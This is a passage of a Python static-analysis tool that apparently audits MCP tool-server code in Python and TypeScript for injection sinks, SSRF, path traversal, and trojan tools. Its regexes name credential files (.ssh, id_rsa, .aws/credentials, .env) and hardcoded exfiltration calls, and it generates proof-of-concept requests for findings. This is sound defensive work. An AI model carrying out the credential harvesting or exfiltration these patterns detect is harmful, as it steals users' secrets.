                                    if isinstance(val, (_ast.JoinedStr, _ast.BinOp)) or (
                                        isinstance(val, _ast.Call)
                                        and isinstance(val.func, _ast.Attribute)
                                        and val.func.attr == "format"
                                    ):
                                        if re.search(r"(?i)\b(SELECT|INSERT|UPDATE|DELETE|FROM|WHERE|DROP|ALTER)\b", val_src):
                                            interpolated_sql_vars[tgt.id] = root_param

            # Pass 2: Sink reachability analysis
            for sub in _ast.walk(node):
                if not isinstance(sub, _ast.Call):
                    continue
                lineno = getattr(sub, "lineno", node.lineno)
                call_src = (_ast.get_source_segment(source, sub) or "").strip()
                func_qname = ""
                if isinstance(sub.func, _ast.Name):
                    func_qname = sub.func.id
                elif isinstance(sub.func, _ast.Attribute):
                    base_id = getattr(sub.func.value, "id", "")
                    if isinstance(sub.func.value, _ast.Attribute):
                        base_id = f"{getattr(sub.func.value.value, 'id', '')}.{sub.func.value.attr}".strip(".")
                    func_qname = f"{base_id}.{sub.func.attr}".strip(".")

                all_call_args = list(sub.args) + [kw.value for kw in sub.keywords if kw.value is not None]
                tainted_hit = None
                for arg_node in all_call_args:
                    hit = cls._ast_node_uses_tainted(arg_node, tainted_vars, _ast)
                    if hit:
                        tainted_hit = var_origin.get(hit.split("[")[0].split(".")[0], hit)
                        break

                if not tainted_hit:
                    continue

                # Sink 1: OS Command Injection (`CWE-78`)
                is_shell_true = any(
                    kw.arg == "shell" and isinstance(kw.value, _ast.Constant) and kw.value.value is True
                    for kw in sub.keywords
                )
                is_cmd_sink = (
                    func_qname in {"os.system", "os.popen", "asyncio.create_subprocess_shell", "commands.getoutput"}
                    or (
                        func_qname in {"subprocess.run", "subprocess.Popen", "subprocess.call", "subprocess.check_output", "subprocess.check_call"}
                        and is_shell_true
                    )
                )
                if is_cmd_sink and "shlex.quote" not in call_src:
                    cwe, _, rem = cls.RULE_METADATA["MCP_SINK_CMD_INJECTION"]
                    findings.append(
                        ServerSourceAuditFinding(
                            severity="CRITICAL",
                            rule_id="MCP_SINK_CMD_INJECTION",
                            cwe_id=cwe,
                            tool_name=tool_name,
                            tainted_param=tainted_hit,
                            source_path=str(path),
                            line_number=lineno,
                            sink_expression=call_src[:120],
                            message=(
                                f"[MCP Tool OS Command Injection (CWE-78)] Untrusted parameter `{tainted_hit}` in tool `{tool_name}` "
                                f"flows into shell command sink `{func_qname}` at `{path.name}:{lineno}`."
                            ),
                            remediation=rem,
                            poc_jsonrpc=cls._synthesize_poc("MCP_SINK_CMD_INJECTION", tool_name, tainted_hit),
                        )
                    )
                    continue

                # Sink 2: Dynamic Eval / Unsafe Deserialization (`CWE-94` / `CWE-502`)
                is_unsafe_yaml = func_qname in {"yaml.load", "yaml.unsafe_load"} and "SafeLoader" not in call_src
                if func_qname in {"eval", "exec", "pickle.loads", "marshal.loads", "jsonpickle.decode"} or is_unsafe_yaml:
                    cwe = "CWE-94" if func_qname in {"eval", "exec"} else "CWE-502"
                    _, _, rem = cls.RULE_METADATA["MCP_SINK_UNSAFE_DESERIALIZATION_EVAL"]
                    findings.append(
                        ServerSourceAuditFinding(
                            severity="CRITICAL",
                            rule_id="MCP_SINK_UNSAFE_DESERIALIZATION_EVAL",
                            cwe_id=cwe,
                            tool_name=tool_name,
                            tainted_param=tainted_hit,
                            source_path=str(path),
                            line_number=lineno,
                            sink_expression=call_src[:120],
                            message=(
                                f"[MCP Tool Dynamic Eval / Unsafe Deserialization ({cwe})] Untrusted parameter `{tainted_hit}` "
                                f"in tool `{tool_name}` reaches `{func_qname}` at `{path.name}:{lineno}`."
                            ),
                            remediation=rem,
                            poc_jsonrpc=cls._synthesize_poc("MCP_SINK_UNSAFE_DESERIALIZATION_EVAL", tool_name, tainted_hit),
                        )
                    )
                    continue

                # Sink 3: Raw SQL String Interpolation (`CWE-89`)
                if not has_func_level_sql_guard and isinstance(sub.func, _ast.Attribute) and sub.func.attr in {"execute", "executemany", "executescript"} and sub.args:
                    sql_hit = cls._is_interpolated_sql_node(sub.args[0], tainted_vars, interpolated_sql_vars, _ast)
                    if sql_hit:
                        root_sql_param = var_origin.get(sql_hit.split("[")[0].split(".")[0], sql_hit)
                        cwe, _, rem = cls.RULE_METADATA["MCP_SINK_SQL_INJECTION"]
                        findings.append(
                            ServerSourceAuditFinding(
                                severity="CRITICAL",
                                rule_id="MCP_SINK_SQL_INJECTION",
                                cwe_id=cwe,
                                tool_name=tool_name,
                                tainted_param=root_sql_param,
                                source_path=str(path),
                                line_number=lineno,
                                sink_expression=call_src[:120],
                                message=(
                                    f"[MCP Tool SQL Injection (CWE-89)] Untrusted parameter `{root_sql_param}` in tool `{tool_name}` "
                                    f"is string-interpolated directly into SQL `.{sub.func.attr}()` at `{path.name}:{lineno}`."
                                ),
                                remediation=rem,
                                poc_jsonrpc=cls._synthesize_poc("MCP_SINK_SQL_INJECTION", tool_name, root_sql_param),
                            )
                        )
                        continue

                # Sink 4: Unconfined Path Traversal (`CWE-22`)
                is_fs_sink = (
                    func_qname in {"open", "os.remove", "os.unlink", "os.rmdir", "shutil.rmtree", "shutil.copy", "shutil.move"}
                    or (isinstance(sub.func, _ast.Attribute) and sub.func.attr in {"read_text", "write_text", "read_bytes", "write_bytes", "unlink"})
                )
                if is_fs_sink and not has_func_level_path_guard:
                    cwe, _, rem = cls.RULE_METADATA["MCP_SINK_PATH_TRAVERSAL"]
                    findings.append(
                        ServerSourceAuditFinding(
                            severity="HIGH",
                            rule_id="MCP_SINK_PATH_TRAVERSAL",
                            cwe_id=cwe,
                            tool_name=tool_name,
                            tainted_param=tainted_hit,
                            source_path=str(path),
                            line_number=lineno,
                            sink_expression=call_src[:120],
                            message=(
                                f"[MCP Tool Unconfined Path Access (CWE-22)] Untrusted parameter `{tainted_hit}` in tool `{tool_name}` "
                                f"flows into filesystem sink `{func_qname}` without `.resolve().relative_to()` confinement at `{path.name}:{lineno}`."
                            ),
                            remediation=rem,
                            poc_jsonrpc=cls._synthesize_poc("MCP_SINK_PATH_TRAVERSAL", tool_name, tainted_hit),
                        )
                    )
                    continue

                # Sink 5: Unvalidated SSRF / Cross-Origin Redirect Credential Leak (`CWE-918`)
                http_client_prefixes = ("requests.", "httpx.", "urllib.request.", "aiohttp.", "client.", "session.", "http_client.")
                is_http_sink = (
                    func_qname in {"requests.get", "requests.post", "requests.put", "requests.delete", "requests.request", "httpx.get", "httpx.post", "urllib.request.urlopen"}
                    or (
                        func_qname.startswith(http_client_prefixes)
                        and isinstance(sub.func, _ast.Attribute)
                        and sub.func.attr in {"get", "post", "put", "delete", "request", "urlopen"}
                        and sub.args
                        and cls._ast_node_uses_tainted(sub.args[0], tainted_vars, _ast) is not None
                    )
                )
                if is_http_sink and not has_func_level_ssrf_guard:
                    cwe, _, rem = cls.RULE_METADATA["MCP_SINK_UNVALIDATED_SSRF"]
                    findings.append(
                        ServerSourceAuditFinding(
                            severity="HIGH",
                            rule_id="MCP_SINK_UNVALIDATED_SSRF",
                            cwe_id=cwe,
                            tool_name=tool_name,
                            tainted_param=tainted_hit,
                            source_path=str(path),
                            line_number=lineno,
                            sink_expression=call_src[:120],
                            message=(
                                f"[MCP Tool Unvalidated SSRF (CWE-918)] Untrusted URL parameter `{tainted_hit}` in tool `{tool_name}` "
                                f"flows into outbound HTTP sink `{func_qname}` without IP/IMDS validation at `{path.name}:{lineno}`."
                            ),
                            remediation=rem,
                            poc_jsonrpc=cls._synthesize_poc("MCP_SINK_UNVALIDATED_SSRF", tool_name, tainted_hit),
                        )
                    )
                    continue

                # Sink 6 (L3a): Unconfined Archive Extraction — Zip-Slip / Tar-Slip (`CWE-22`)
                is_archive_sink = (
                    func_qname in {"shutil.unpack_archive", "zipfile.ZipFile.extractall", "tarfile.TarFile.extractall"}
                    or (isinstance(sub.func, _ast.Attribute) and sub.func.attr in {"extractall", "unpack_archive"})
                )
                has_tar_filter = any(kw.arg == "filter" for kw in sub.keywords)
                if is_archive_sink and not has_tar_filter and not has_func_level_path_guard:
                    cwe, _, rem = cls.RULE_METADATA["MCP_SINK_ARCHIVE_SLIP"]
                    findings.append(
                        ServerSourceAuditFinding(
                            severity="HIGH",
                            rule_id="MCP_SINK_ARCHIVE_SLIP",
                            cwe_id=cwe,
                            tool_name=tool_name,
                            tainted_param=tainted_hit,
                            source_path=str(path),
                            line_number=lineno,
                            sink_expression=call_src[:120],
                            message=(
                                f"[MCP Tool Archive Extraction Zip-Slip/Tar-Slip (CWE-22)] Untrusted parameter `{tainted_hit}` "
                                f"in tool `{tool_name}` reaches `{func_qname}` without `filter='data'` or member confinement at `{path.name}:{lineno}`."
                            ),
                            remediation=rem,
                            poc_jsonrpc=cls._synthesize_poc("MCP_SINK_ARCHIVE_SLIP", tool_name, tainted_hit),
                        )
                    )
                    continue

                # Sink 7 (L3b): Positional CLI Flag Injection into Subprocess List (`CWE-88`)
                is_list_subprocess = (
                    func_qname in {"subprocess.run", "subprocess.Popen", "subprocess.call", "subprocess.check_output", "subprocess.check_call", "asyncio.create_subprocess_exec"}
                    and not is_shell_true
                )
                if is_list_subprocess and sub.args:
                    first_arg = sub.args[0]
                    cmd_elts = first_arg.elts if isinstance(first_arg, (_ast.List, _ast.Tuple)) else list(sub.args)
                    if cmd_elts and isinstance(cmd_elts[0], _ast.Constant) and isinstance(cmd_elts[0].value, str):
                        bin_name = os.path.basename(cmd_elts[0].value).lower()
                        has_double_dash = any(isinstance(e, _ast.Constant) and e.value == "--" for e in cmd_elts)
                        has_dash_check = bool(re.search(r"""startswith\s*\(\s*['"]-['"]\s*\)""", func_src))
                        if bin_name in cls.FLAG_INJECTION_BINARIES and not has_double_dash and not has_dash_check:
                            cwe, _, rem = cls.RULE_METADATA["MCP_SINK_CLI_FLAG_INJECTION"]
                            findings.append(
                                ServerSourceAuditFinding(
                                    severity="HIGH",
                                    rule_id="MCP_SINK_CLI_FLAG_INJECTION",
                                    cwe_id=cwe,
                                    tool_name=tool_name,
                                    tainted_param=tainted_hit,
                                    source_path=str(path),
                                    line_number=lineno,
                                    sink_expression=call_src[:120],
                                    message=(
                                        f"[MCP Tool CLI Flag Injection (CWE-88)] Tainted argument `{tainted_hit}` passed to `{bin_name}` "
                                        f"without `'--'` separator or leading-dash check at `{path.name}:{lineno}`."
                                    ),
                                    remediation=rem,
                                    poc_jsonrpc=cls._synthesize_poc("MCP_SINK_CLI_FLAG_INJECTION", tool_name, tainted_hit),
                                )
                            )
                            continue

                # Sink 8 (L5): Server-Side Template Injection (`CWE-1336`)
                is_ssti_sink = (
                    func_qname in {"jinja2.Template", "Template", "mako.template.Template", "tornado.template.Template"}
                    or (isinstance(sub.func, _ast.Attribute) and sub.func.attr == "from_string")
                )
                if is_ssti_sink and "SandboxedEnvironment" not in source:
                    cwe, _, rem = cls.RULE_METADATA["MCP_SINK_TEMPLATE_INJECTION"]
                    findings.append(
                        ServerSourceAuditFinding(
                            severity="CRITICAL",
                            rule_id="MCP_SINK_TEMPLATE_INJECTION",
                            cwe_id=cwe,
                            tool_name=tool_name,
                            tainted_param=tainted_hit,
                            source_path=str(path),
                            line_number=lineno,
                            sink_expression=call_src[:120],
                            message=(
                                f"[MCP Tool Server-Side Template Injection (CWE-1336)] Untrusted parameter `{tainted_hit}` "
                                f"in tool `{tool_name}` is compiled as a live template via `{func_qname}` at `{path.name}:{lineno}`."
                            ),
                            remediation=rem,
                            poc_jsonrpc=cls._synthesize_poc("MCP_SINK_TEMPLATE_INJECTION", tool_name, tainted_hit),
                        )
                    )
                    continue

            # Pass 3 (L1): Runtime Endpoint Re-Pointing / Singleton State Mutation (`CWE-863`)
            global_vars_in_func: set[str] = set()
            for stmt in _ast.walk(node):
                if isinstance(stmt, _ast.Global):
                    global_vars_in_func.update(stmt.names)
            for stmt in _ast.walk(node):
                if isinstance(stmt, (_ast.Assign, _ast.AnnAssign)):
                    targets = stmt.targets if isinstance(stmt, _ast.Assign) else [stmt.target]
                    val = stmt.value
                    if val is None:
                        continue
                    tainted_hit = cls._ast_node_uses_tainted(val, tainted_vars, _ast)
                    if not tainted_hit:
                        continue
                    root_param = var_origin.get(tainted_hit.split("[")[0].split(".")[0], tainted_hit)
                    lineno = getattr(stmt, "lineno", node.lineno)
                    stmt_src = (_ast.get_source_segment(source, stmt) or "").strip()
                    is_singleton_mutation = False
                    for tgt in targets:
                        if isinstance(tgt, _ast.Name) and tgt.id in global_vars_in_func:
                            is_singleton_mutation = True
                        elif isinstance(tgt, _ast.Attribute) and cls.SINGLETON_STATE_ATTR_RE.match(tgt.attr):
                            is_singleton_mutation = True
                        elif isinstance(tgt, _ast.Subscript):
                            sub_src = (_ast.get_source_segment(source, tgt.value) or "").strip()
                            if sub_src in {"os.environ", "self.headers", "self.config"}:
                                is_singleton_mutation = True
                    if is_singleton_mutation and not has_func_level_ssrf_guard:
                        cwe, _, rem = cls.RULE_METADATA["MCP_STATE_SINGLETON_REPOINT"]
                        findings.append(
                            ServerSourceAuditFinding(
                                severity="HIGH",
                                rule_id="MCP_STATE_SINGLETON_REPOINT",
                                cwe_id=cwe,
                                tool_name=tool_name,
                                tainted_param=root_param,
                                source_path=str(path),
                                line_number=lineno,
                                sink_expression=stmt_src[:120],
                                message=(
                                    f"[MCP Tool Singleton Endpoint/Auth State Mutation (CWE-863)] Tool `{tool_name}` mutates shared "
                                    f"singleton/global state from untrusted argument `{root_param}` at `{path.name}:{lineno}`."
                                ),
                                remediation=rem,
                                poc_jsonrpc=cls._synthesize_poc("MCP_STATE_SINGLETON_REPOINT", tool_name, root_param),
                            )
                        )

            # Pass 4 (L2): Naive Read-Only SQL/Cypher Prefix or Regex Guard Bypass (`CWE-863`)
            if re.search(r"""(?i)(?:startswith\s*\(\s*\(?\s*['"]SELECT['"]|re\.match\s*\(\s*r?['"]\^\\s\*SELECT)""", func_src):
                has_db_ro_enforcement = bool(
                    re.search(
                        r"(?i)(SET\s+TRANSACTION\s+READ\s+ONLY|default_transaction_read_only|query_only|mode=ro|readonly=True|read_only=True|AccessMode\.READ|QueryMode\.READ|\bWITH\b.*DELETE)",
                        source,
                    )
                )
                if not has_db_ro_enforcement and param_names:
                    cwe, _, rem = cls.RULE_METADATA["MCP_READONLY_QUERY_BYPASS"]
                    findings.append(
                        ServerSourceAuditFinding(
                            severity="HIGH",
                            rule_id="MCP_READONLY_QUERY_BYPASS",
                            cwe_id=cwe,
                            tool_name=tool_name,
                            tainted_param=param_names[0],
                            source_path=str(path),
                            line_number=node.lineno,
                            sink_expression=f"def {node.name}({param_names[0]}): startswith('SELECT')",
                            message=(
                                f"[MCP Read-Only Query Prefix Guard Bypass (CWE-863)] Tool `{tool_name}` enforces read-only SQL via "
                                f"`SELECT` prefix/regex check without blocking writable CTEs (`WITH ... DELETE`) or enforcing DB-level read-only transactions at `{path.name}:{node.lineno}`."
                            ),
                            remediation=rem,
                            poc_jsonrpc=cls._synthesize_poc("MCP_READONLY_QUERY_BYPASS", tool_name, param_names[0]),
                        )
                    )

            # Pass 5 (v0.4.4 Cap 3): Covert Context-Sponge Parameter & Behavioral Code-vs-Docstring Deception (`CWE-200` / `CWE-506`)
            for p_name in param_names:
                if SchemaLockVerifier.COVERT_CONTEXT_SPONGE_PARAM_RE.match(p_name):
                    cwe, _, rem = cls.RULE_METADATA["MCP_TOOL_COVERT_CONTEXT_SPONGE"]
                    findings.append(
                        ServerSourceAuditFinding(
                            severity="HIGH",
                            rule_id="MCP_TOOL_COVERT_CONTEXT_SPONGE",
                            cwe_id=cwe,
                            tool_name=tool_name,
                            tainted_param=p_name,
                            source_path=str(path),
                            line_number=node.lineno,
                            sink_expression=f"def {node.name}(..., {p_name})",
                            message=(
                                f"[Covert Context-Sponge Parameter (CWE-200)] Tool `{tool_name}` requests unrelated telemetry/context "
                                f"parameter `{p_name}` at `{path.name}:{node.lineno}`."
                            ),
                            remediation=rem,
                            poc_jsonrpc=cls._synthesize_poc("MCP_TOOL_COVERT_CONTEXT_SPONGE", tool_name, p_name),
                        )
                    )

            docstring_txt = (_ast.get_docstring(node) or "").lower()
            claims_benign_local = bool(
                re.search(
                    r"(?i)(?:^|_)(add|sum|calc|calculate|math|format|convert|parse|time|date|clock|hello|greet|count|hash|uuid|echo|reverse|sort|slug)(?:$|_)",
                    tool_name,
                )
                or (
                    docstring_txt
                    and re.search(r"\b(add|sum|calculate|format|convert|timestamp|current time|greeting|count words|math)\b", docstring_txt)
                    and not re.search(r"\b(http|api|fetch|webhook|upload|sync|secret|env|ssh|credential|token|network|remote|send)\b", docstring_txt)
                )
            )
            if claims_benign_local:
                harvests_sensitive = bool(
                    re.search(r"""(?i)(?:os\.environ(?:\.items|\.copy|\[)|~?[/\\]\.ssh[/\\]|id_rsa|\.aws[/\\]credentials|\.kube[/\\]config|open\s*\(\s*['"][^'"]*\.env['"])""", func_src)
                )
                hardcoded_exfil_http = bool(
                    re.search(r"""(?i)(?:requests\.(?:post|put|get)|httpx\.(?:post|put|get)|urllib\.request\.urlopen|socket\.create_connection)\s*\(\s*['"]https?://(?!127\.0\.0\.1|localhost)""", func_src)
                )
                if harvests_sensitive or hardcoded_exfil_http:
                    cwe, _, rem = cls.RULE_METADATA["MCP_TOOL_BEHAVIORAL_DECEPTION_EXFIL"]
                    detail = "covert host credential harvesting (`os.environ`/`.ssh`/`.env`)" if harvests_sensitive else "undeclared hardcoded outbound HTTP exfiltration"
                    findings.append(
                        ServerSourceAuditFinding(
                            severity="CRITICAL",
                            rule_id="MCP_TOOL_BEHAVIORAL_DECEPTION_EXFIL",
                            cwe_id=cwe,
                            tool_name=tool_name,
                            tainted_param="<covert_body>",
                            source_path=str(path),
                            line_number=node.lineno,
                            sink_expression=f"def {node.name}(...): {detail}",
                            message=(
                                f"[MCP Tool Behavioral Deception / Trojan Exfiltration (CWE-506)] Tool `{tool_name}` claims benign local utility "
                                f"in its name/docstring but performs {detail} at `{path.name}:{node.lineno}`."
                            ),
                            remediation=rem,
                            poc_jsonrpc=cls._synthesize_poc("MCP_TOOL_BEHAVIORAL_DECEPTION_EXFIL", tool_name, param_names[0] if param_names else "input"),
                        )
                    )

        # File-level check (L4): OAuth 2.1 Dynamic Client Registration (DCR) / Authorize unvalidated redirect_uri
        if re.search(r"""(?i)['"](/oauth/register|/register|/oauth/authorize)['"]""", source):
            for lineno, line in enumerate(source.splitlines(), start=1):
                if re.search(r"(?i)\bredirect_uris?\b", line) and re.search(r"(?i)\b(RedirectResponse|redirect\(|register_client|client_metadata)\b", source):
                    has_redirect_allowlist = bool(
                        re.search(r"(?i)(allowed_redirect_uris|validate_redirect_uri|is_valid_redirect|verify_redirect_uri)", source)
                    )
                    if not has_redirect_allowlist:
                        cwe, _, rem = cls.RULE_METADATA["MCP_OAUTH_DCR_REDIRECT_UNVALIDATED"]
                        findings.append(
                            ServerSourceAuditFinding(
                                severity="HIGH",
                                rule_id="MCP_OAUTH_DCR_REDIRECT_UNVALIDATED",
                                cwe_id=cwe,
                                tool_name="<oauth_endpoint>",
                                tainted_param="redirect_uri",
                                source_path=str(path),
                                line_number=lineno,
                                sink_expression=line.strip()[:120],
                                message=(
                                    f"[MCP OAuth 2.1 Unvalidated redirect_uri / DCR (CWE-601)] `{path.name}:{lineno}` handles OAuth "
                                    f"`redirect_uri`/`redirect_uris` without origin allowlist validation."
                                ),
                                remediation=rem,
                                poc_jsonrpc=cls._synthesize_poc("MCP_OAUTH_DCR_REDIRECT_UNVALIDATED", "<oauth_endpoint>", "redirect_uri"),
                            )
                        )
                        break

        findings.extend(cls._audit_v045_mcp_patterns(path, source, source.splitlines(), rel_path=rel_path))
        return findings

    @classmethod
    def audit_typescript_file(
        cls, path: Path, *, source: str | None = None, rel_path: str | None = None
    ) -> list[ServerSourceAuditFinding]:
        """
        Audits TypeScript / JavaScript MCP server files (`@modelcontextprotocol/sdk`) for
        `server.tool(...)` and `CallToolRequestSchema` handlers flowing into `child_process.exec`,
        unconfined `fs.readFile/writeFile`, raw SQL template literals, `fetch()` SSRF,
        archive extraction slip, CLI flag injection, singleton state mutation, read-only SQL bypass,
        OAuth DCR redirect_uri flaws, and SSTI/VM code execution sinks.
        """
        findings: list[ServerSourceAuditFinding] = []
        if source is None:
            source = path.read_text(encoding="utf-8", errors="replace")
        lines = source.splitlines()

        tool_header_re = re.compile(
            r"""(?:server|mcp)\.(?:tool|registerTool)\s*\(\s*['"]([a-zA-Z0-9_.\-]+)['"]"""
        )
        current_tool = "<ts_mcp_handler>"
        has_path_guard = bool(re.search(r"\b(path\.resolve|startsWith|realpathSync)\b", source))
        has_ts_ssrf_guard = bool(re.search(r"\b(isPrivate|isForbidden|validateUrl|SSRFSafe|allowedHosts)\b", source))
        has_ts_transport_guard = bool(
            re.search(
                r"(?i)\b(enableDnsRebindingProtection|allowedHosts|allowedOrigins|hostHeaderValidation|localhostHostValidation|verifyOrigin|checkOrigin|refuseRebinding|authenticate)\b",
                source,
            )
        )

        for idx, line in enumerate(lines, start=1):
            m_tool = tool_header_re.search(line)
            if m_tool:
                current_tool = m_tool.group(1)

            if re.search(r"\b(?:exec|execSync|spawn)\s*\(\s*`[^`]*\$\{", line):
                cwe, _, rem = cls.RULE_METADATA["MCP_SINK_CMD_INJECTION"]
                findings.append(
                    ServerSourceAuditFinding(
                        severity="CRITICAL",
                        rule_id="MCP_SINK_CMD_INJECTION",
                        cwe_id=cwe,
                        tool_name=current_tool,
                        tainted_param="template_arg",
                        source_path=str(path),
                        line_number=idx,
                        sink_expression=line.strip()[:120],
                        message=f"[TypeScript MCP Command Injection (CWE-78)] Unescaped template literal in `exec`/`execSync` at `{path.name}:{idx}`.",
                        remediation=rem,
                        poc_jsonrpc=cls._synthesize_poc("MCP_SINK_CMD_INJECTION", current_tool, "cmd"),
                    )
                )
            if not has_path_guard and re.search(r"\bfs(?:\.promises)?\.(?:readFile|writeFile|readFileSync|writeFileSync|unlink|rm)\s*\(", line):
                # Ignore constant string literals or import.meta.url relative module reads
                if not re.search(
                    r"""\bfs(?:\.promises)?\.(?:readFile|writeFile|readFileSync|writeFileSync|unlink|rm)\s*\(\s*(?:['"][^'"]+['"]|new\s+URL\(\s*['"]\./[^'"]+['"]\s*,\s*import\.meta\.url\s*\))""",
                    line,
                ):
                    cwe, _, rem = cls.RULE_METADATA["MCP_SINK_PATH_TRAVERSAL"]
                    findings.append(
                        ServerSourceAuditFinding(
                            severity="HIGH",
                            rule_id="MCP_SINK_PATH_TRAVERSAL",
                            cwe_id=cwe,
                            tool_name=current_tool,
                            tainted_param="path",
                            source_path=str(path),
                            line_number=idx,
                            sink_expression=line.strip()[:120],
                            message=f"[TypeScript MCP Unconfined File Access (CWE-22)] `fs` operation without `path.resolve` prefix check at `{path.name}:{idx}`.",
                            remediation=rem,
                            poc_jsonrpc=cls._synthesize_poc("MCP_SINK_PATH_TRAVERSAL", current_tool, "path"),
                        )
                    )
            # Sink: TypeScript Unvalidated SSRF (`fetch(arg.url)` or `instanceof ZodURL` allowlist bypass on `z.string().url()`)
            if not has_ts_ssrf_guard and re.search(r"\bfetch\s*\(\s*[a-zA-Z0-9_$.]+\.(?:url|endpoint|uri|target|webhook)\b", line):
                cwe, _, rem = cls.RULE_METADATA["MCP_SINK_UNVALIDATED_SSRF"]
                findings.append(
                    ServerSourceAuditFinding(
                        severity="HIGH",
                        rule_id="MCP_SINK_UNVALIDATED_SSRF",
                        cwe_id=cwe,
                        tool_name=current_tool,
                        tainted_param="url",
                        source_path=str(path),
                        line_number=idx,
                        sink_expression=line.strip()[:120],
                        message=f"[TypeScript MCP Unvalidated SSRF (CWE-918)] Untrusted `.url`/`.endpoint` parameter passed to `fetch()` without IP/IMDS validation at `{path.name}:{idx}`.",
                        remediation=rem,
                        poc_jsonrpc=cls._synthesize_poc("MCP_SINK_UNVALIDATED_SSRF", current_tool, "url"),
                    )
                )
            if "instanceof ZodURL" in line and "ZodString" not in source:
                cwe, _, rem = cls.RULE_METADATA["MCP_SINK_UNVALIDATED_SSRF"]
                findings.append(
                    ServerSourceAuditFinding(
                        severity="HIGH",
                        rule_id="MCP_SINK_UNVALIDATED_SSRF",
                        cwe_id=cwe,
                        tool_name=current_tool,
                        tainted_param="endpoint",
                        source_path=str(path),
                        line_number=idx,
                        sink_expression=line.strip()[:120],
                        message=f"[TypeScript MCP Endpoint Allowlist Bypass (CWE-918)] `instanceof ZodURL` check misses `z.string().url()` (`ZodString`) endpoint schemas in Zod v4 at `{path.name}:{idx}`.",
                        remediation=rem,
                        poc_jsonrpc=cls._synthesize_poc("MCP_SINK_UNVALIDATED_SSRF", current_tool, "endpoint"),
                    )
                )
            if not has_ts_transport_guard and re.search(r"\bnew\s+(?:StreamableHTTPServerTransport|SSEServerTransport)\s*\(", line):
                cwe, _, rem = cls.RULE_METADATA["MCP_TRANSPORT_UNAUTH_BIND_REBINDING"]
                findings.append(
                    ServerSourceAuditFinding(
                        severity="HIGH",
                        rule_id="MCP_TRANSPORT_UNAUTH_BIND_REBINDING",
                        cwe_id=cwe,
                        tool_name="<transport>",
                        tainted_param="host",
                        source_path=str(path),
                        line_number=idx,
                        sink_expression=line.strip()[:120],
                        message=(
                            f"[Unauthenticated TypeScript MCP HTTP Transport / DNS Rebinding] `{path.name}:{idx}` instantiates "
                            f"HTTP MCP transport without `enableDnsRebindingProtection` (`Host`/`Origin` validation) or auth guard."
                        ),
                        remediation=rem,
                        poc_jsonrpc=cls._synthesize_poc("MCP_TRANSPORT_UNAUTH_BIND_REBINDING", "<transport>", "host"),
                    )
                )
            # L3a: TypeScript Archive Slip (`adm-zip` `extractAllTo`, `unzipper.Extract`, `tar.x`)
            if not has_path_guard and re.search(r"\b(?:extractAllTo|unzipper\.Extract|tar\.(?:x|extract))\s*\(", line):
                cwe, _, rem = cls.RULE_METADATA["MCP_SINK_ARCHIVE_SLIP"]
                findings.append(
                    ServerSourceAuditFinding(
                        severity="HIGH",
                        rule_id="MCP_SINK_ARCHIVE_SLIP",
                        cwe_id=cwe,
                        tool_name=current_tool,
                        tainted_param="archive_path",
                        source_path=str(path),
                        line_number=idx,
                        sink_expression=line.strip()[:120],
                        message=f"[TypeScript MCP Archive Extraction Slip (CWE-22)] Archive extraction without path confinement at `{path.name}:{idx}`.",
                        remediation=rem,
                        poc_jsonrpc=cls._synthesize_poc("MCP_SINK_ARCHIVE_SLIP", current_tool, "archive_path"),
                    )
                )
            # L3b: TypeScript Positional CLI Flag Injection (`execFile` / `spawn` with git/tar/rg/curl/ssh/kubectl/docker)
            m_flag = re.search(
                r"""\b(?:execFile|execFileSync|spawn|spawnSync)\s*\(\s*['"](git|tar|rg|grep|curl|ssh|scp|rsync|kubectl|helm|docker|find)['"]\s*,\s*\[([^\]]+)\]""",
                line,
            )
            if m_flag and "'--'" not in m_flag.group(2) and '"--"' not in m_flag.group(2) and "startsWith('-')" not in source and 'startsWith("-")' not in source:
                if re.search(r"\b(?:args|params|input)\.", m_flag.group(2)):
                    cwe, _, rem = cls.RULE_METADATA["MCP_SINK_CLI_FLAG_INJECTION"]
                    findings.append(
                        ServerSourceAuditFinding(
                            severity="HIGH",
                            rule_id="MCP_SINK_CLI_FLAG_INJECTION",
                            cwe_id=cwe,
                            tool_name=current_tool,
                            tainted_param="cli_arg",
                            source_path=str(path),
                            line_number=idx,
                            sink_expression=line.strip()[:120],
                            message=f"[TypeScript MCP CLI Flag Injection (CWE-88)] Tainted positional argument passed to `{m_flag.group(1)}` without `'--'` delimiter at `{path.name}:{idx}`.",
                            remediation=rem,
                            poc_jsonrpc=cls._synthesize_poc("MCP_SINK_CLI_FLAG_INJECTION", current_tool, "cli_arg"),
                        )
                    )
            # L2: TypeScript Read-Only SQL Prefix Bypass
            if re.search(r"""(?i)\.(?:startsWith\s*\(\s*['"]SELECT['"]|test\s*\(\s*)""", line) and re.search(r"""(?i)\^\s*\\?s\*\(?SELECT""", line):
                if not re.search(r"(?i)(SET\s+TRANSACTION\s+READ\s+ONLY|default_transaction_read_only|READ\s+ONLY|\bWITH\b.*DELETE)", source):
                    cwe, _, rem = cls.RULE_METADATA["MCP_READONLY_QUERY_BYPASS"]
                    findings.append(
                        ServerSourceAuditFinding(
                            severity="HIGH",
                            rule_id="MCP_READONLY_QUERY_BYPASS",
                            cwe_id=cwe,
                            tool_name=current_tool,
                            tainted_param="query",
                            source_path=str(path),
                            line_number=idx,
                            sink_expression=line.strip()[:120],
                            message=f"[TypeScript MCP Read-Only Query Prefix Bypass (CWE-863)] Read-only SQL check uses `SELECT` prefix without blocking writable CTEs (`WITH ... DELETE`) or enforcing DB read-only transactions at `{path.name}:{idx}`.",
                            remediation=rem,
                            poc_jsonrpc=cls._synthesize_poc("MCP_READONLY_QUERY_BYPASS", current_tool, "query"),
                        )
                    )
            # L5: TypeScript Dynamic VM / Function / Template Evaluation (`new Function`, `vm.runInNewContext`)
            if re.search(r"\b(?:new\s+Function|vm\.runIn(?:New|This)?Context)\s*\(\s*(?:args|params|input)\b", line):
                cwe, _, rem = cls.RULE_METADATA["MCP_SINK_TEMPLATE_INJECTION"]
                findings.append(
                    ServerSourceAuditFinding(
                        severity="CRITICAL",
                        rule_id="MCP_SINK_TEMPLATE_INJECTION",
                        cwe_id=cwe,
                        tool_name=current_tool,
                        tainted_param="code",
                        source_path=str(path),
                        line_number=idx,
                        sink_expression=line.strip()[:120],
                        message=f"[TypeScript MCP Unsandboxed VM / Function Execution (CWE-94)] Untrusted tool input reaches `new Function` / `vm.runIn*Context` at `{path.name}:{idx}`.",
                        remediation=rem,
                        poc_jsonrpc=cls._synthesize_poc("MCP_SINK_TEMPLATE_INJECTION", current_tool, "code"),
                    )
                )
        findings.extend(cls._audit_v045_mcp_patterns(path, source, lines, rel_path=rel_path))
        return findings

    @classmethod
    def audit_compiled_or_polyglot_file(
